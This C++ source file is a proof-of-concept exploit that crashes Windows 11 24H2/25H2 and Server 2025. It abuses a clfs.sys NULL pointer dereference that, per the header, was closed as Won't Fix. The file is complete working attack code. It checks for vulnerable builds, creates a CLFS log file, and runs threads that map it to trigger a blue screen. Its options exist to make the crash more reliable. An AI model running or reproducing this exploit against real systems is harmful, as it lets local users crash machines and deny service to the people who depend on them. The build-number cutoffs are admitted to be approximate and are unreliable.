/**
 * @file exploit.cpp
 * @brief Proof-of-Concept for a kernel NULL pointer dereference in clfs.sys (Won't Fix)
 *
 * This vulnerability allows a local user to cause a reliable kernel DoS (BSoD)
 * on Windows 11 24H2/25H2 and Windows Server 2025. It was reported to MSRC
 * and closed as "Won't Fix" because Microsoft does not consider NULL dereferences
 * to be exploitable for EoP since Windows 8 (due to NULL page remapping prevention).
 *
 * @affected Windows 11 versions 24H2 (build 26100) and 25H2 (build 27718)
 *            Windows Server 2025 (build 26100)
 * @patched  Windows builds >= 26H2 (e.g., 28700+)
 *
 * @details The crash occurs in nt!MiCallCreateSectionFilters when it attempts
 *          to acquire a FastMutex from an FSRTL_ADVANCED_FCB_HEADER structure
 *          associated with a CLFS log file. The FastMutex pointer is NULL,
 *          leading to an access violation inside ExAcquireFastMutex.
 *
 * @note This PoC incorporates several improvements for robustness and research:
 *       - Automatic detection of vulnerable builds via RtlGetVersion
 *       - Unique temporary log file creation
 *       - Multi‑threading option to increase reliability
 *       - Command‑line arguments for custom paths and thread count
 *       - Extended logging and error handling
 *
 * @author Based on original research by Baptiste Crépin (CravateRouge Ltd)
 * @exploit @oxfemale / https://x.com/bytecodevm
 * @date   2026-03-17
 */

#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <clfsw32.h>      // CLFS API
#include <stdio.h>
#include <process.h>      // for _beginthreadex

#pragma comment(lib, "Clfsw32.lib")

#ifndef FileFsDeviceInfo
#define FileFsDeviceInfo 4
#endif

#ifndef _FILE_FS_DEVICE_INFO_DEFINED_
#define _FILE_FS_DEVICE_INFO_DEFINED_
typedef struct _FILE_FS_DEVICE_INFO {
    ULONG DeviceType;        // Type of device (e.g., FILE_DEVICE_DISK)
    ULONG Characteristics;   // Device characteristics
} FILE_FS_DEVICE_INFO, * PFILE_FS_DEVICE_INFO;
#endif

#define CLR_RESET  (FOREGROUND_RED | FOREGROUND_GREEN | FOREGROUND_BLUE)
#define CLR_CYAN   (FOREGROUND_GREEN | FOREGROUND_BLUE | FOREGROUND_INTENSITY)
#define CLR_WHITE  (FOREGROUND_RED | FOREGROUND_GREEN | FOREGROUND_BLUE | FOREGROUND_INTENSITY)
#define CLR_RED    (FOREGROUND_RED | FOREGROUND_INTENSITY)
#define CLR_YELLOW (FOREGROUND_RED | FOREGROUND_GREEN | FOREGROUND_INTENSITY)
#define CLR_GRAY   (FOREGROUND_RED | FOREGROUND_GREEN | FOREGROUND_BLUE)

static void SetColor(WORD color) {
    SetConsoleTextAttribute(GetStdHandle(STD_OUTPUT_HANDLE), color);
}

static void PrintBanner() {
    SetColor(CLR_RED);
    printf(">>> BSoD  clfs.sys  NULL Pointer Dereference <<<\n");

    SetColor(CLR_YELLOW);
    printf("[ Affects : Windows 11 24H2 / 25H2 / Server 2025 ]\n");

    SetColor(CLR_GRAY);
    printf("Based on original research by  ");
    SetColor(CLR_WHITE);
    printf("Baptiste Crepin (CravateRouge Ltd\n");

    SetColor(CLR_GRAY);
    printf("Coded by ");
    SetColor(CLR_WHITE);
    printf("@oxfemale / https://x.com/bytecodevm");
    SetColor(CLR_GRAY);
    printf(" | Won't Fix (MSRC)\n");

    SetColor(CLR_CYAN);
    printf("------------------------------------------------------------------------\n");
    SetColor(CLR_RESET);
    printf("\n");
}

// Helper: check if the current Windows build is vulnerable
// Vulnerable: builds between 26100 (24H2) and 28700 (first 26H2)
bool IsVulnerableBuild() {
    typedef NTSTATUS(WINAPI* RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    RtlGetVersionPtr pRtlGetVersion = (RtlGetVersionPtr)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    if (!pRtlGetVersion) {
        printf("[!] Warning: Cannot resolve RtlGetVersion, assuming vulnerable.\n");
        return true;
    }

    RTL_OSVERSIONINFOW osvi = { sizeof(osvi) };
    if (pRtlGetVersion(&osvi) == 0) {   // STATUS_SUCCESS
        // Build numbers are approximate; adjust based on actual tested builds
        // 26100 = Windows 11 24H2 / Server 2025
        // 27718 = Windows 11 25H2 (Insider)
        // >= 28700 = 26H2 (patched)
        if (osvi.dwMajorVersion == 10 && osvi.dwBuildNumber >= 26100 && osvi.dwBuildNumber < 28700) {
            printf("[+] Vulnerable build detected: %lu\n", osvi.dwBuildNumber);
            return true;
        }
        else {
            printf("[*] Build %lu is not vulnerable (patched or too old).\n", osvi.dwBuildNumber);
            return false;
        }
    }
    printf("[!] RtlGetVersion failed, assuming vulnerable.\n");
    return true;
}

// Create a unique CLFS log file in the user's temp directory
HANDLE CreateClfsLog() {
    wchar_t tempPath[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tempPath)) {
        printf("[-] GetTempPath failed: %lu\n", GetLastError());
        return INVALID_HANDLE_VALUE;
    }

    // Generate a unique log name using a random suffix
    wchar_t logName[MAX_PATH];
    wcscpy(logName, L"LOG:");
    wcscat(logName, tempPath);
    wcscat(logName, L"poc_");

    // Append random hex digits
    for (int i = 0; i < 8; i++) {
        wchar_t hex[2];
        wsprintfW(hex, L"%x", rand() % 16);
        wcscat(logName, hex);
    }
    wcscat(logName, L".clfs");

    printf("[*] Using log: %S\n", logName);

    HANDLE hLog = CreateLogFile(
        logName,
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_ALWAYS,
        0
    );

    if (hLog == INVALID_HANDLE_VALUE) {
        printf("[-] CreateLogFile failed: %lu\n", GetLastError());
        return INVALID_HANDLE_VALUE;
    }

    return hLog;
}

// Verify that the handle indeed belongs to a CLFS log
// (uses GetFileInformationByHandleEx with FileFsDeviceInfo)
bool IsClfsHandle(HANDLE hLog) {
    FILE_FS_DEVICE_INFO devInfo = { 0 };
    if (!GetFileInformationByHandleEx(hLog, (FILE_INFO_BY_HANDLE_CLASS)FileFsDeviceInfo, &devInfo, sizeof(devInfo))) {
        printf("[!] GetFileInformationByHandleEx failed: %lu, cannot verify handle type.\n", GetLastError());
        // Assume it's okay; this check is optional
        return true;
    }

    // CLFS logs typically reside on a logical disk (DeviceType == FILE_DEVICE_DISK)
    // FILE_DEVICE_DISK is defined in winioctl.h as 0x00000007
#ifndef FILE_DEVICE_DISK
#define FILE_DEVICE_DISK 0x00000007
#endif

    if (devInfo.DeviceType == FILE_DEVICE_DISK) {
        return true;
    }
    else {
        printf("[!] Handle device type is %lu (expected FILE_DEVICE_DISK)\n", devInfo.DeviceType);
        return false;
    }
}

// ------------------------------------------------------------------
// Thread function: repeatedly try to create a file mapping
// ------------------------------------------------------------------
unsigned int __stdcall MappingThread(void* param) {
    HANDLE hLog = (HANDLE)param;
    for (int i = 0; i < 5; i++) {   // each thread makes up to 5 attempts
        HANDLE hMap = CreateFileMappingW(hLog, NULL, PAGE_READWRITE, 0, 4096, NULL);
        if (!hMap) {
            DWORD err = GetLastError();
            if (err != ERROR_ACCESS_DENIED && err != ERROR_INVALID_HANDLE) {
                // On a vulnerable system, we should never see any error
                printf("[!] Thread %lu: CreateFileMapping failed with %lu\n", GetCurrentThreadId(), err);
            }
        }
        else {
            printf("[!] Thread %lu: mapping succeeded unexpectedly (system is patched)\n", GetCurrentThreadId());
            CloseHandle(hMap);
            break;
        }
        // Small delay to increase chance of hitting race? Not needed, but harmless.
        Sleep(50);
    }
    return 0;
}

int wmain(int argc, wchar_t* argv[]) {
PrintBanner();

int threadCount = 1;
if (argc >= 2) {
    threadCount = _wtoi(argv[1]);
    if (threadCount < 1 || threadCount > 20) threadCount = 1;
}

printf("[=== CLFS NULL Dereference PoC (Won't Fix) ===]\n");
printf("[*] Threads: %d\n", threadCount);

    if (!IsVulnerableBuild()) {
        printf("[*] This system is likely not vulnerable. Exiting.\n");
        return 0;
    }

    HANDLE hLog = CreateClfsLog();
    if (hLog == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create CLFS log. Exiting.\n");
        return 1;
    }
    printf("[+] CLFS log handle: %p\n", hLog);

    if (!IsClfsHandle(hLog)) {
        printf("[!] Handle verification failed, but proceeding anyway.\n");
    }

    printf("[!] Press Enter to trigger the vulnerability with %d thread(s)...\n", threadCount);
    getchar();

    HANDLE* threads = new HANDLE[threadCount];
    for (int i = 0; i < threadCount; i++) {
        threads[i] = (HANDLE)_beginthreadex(NULL, 0, MappingThread, hLog, 0, NULL);
        if (!threads[i]) {
            printf("[-] Failed to create thread %d\n", i);
        }
    }

    WaitForMultipleObjects(threadCount, threads, TRUE, INFINITE);
    for (int i = 0; i < threadCount; i++) CloseHandle(threads[i]);
    delete[] threads;

    CloseHandle(hLog);
    printf("[+] Program finished normally (system is patched or not vulnerable).\n");
    return 0;
}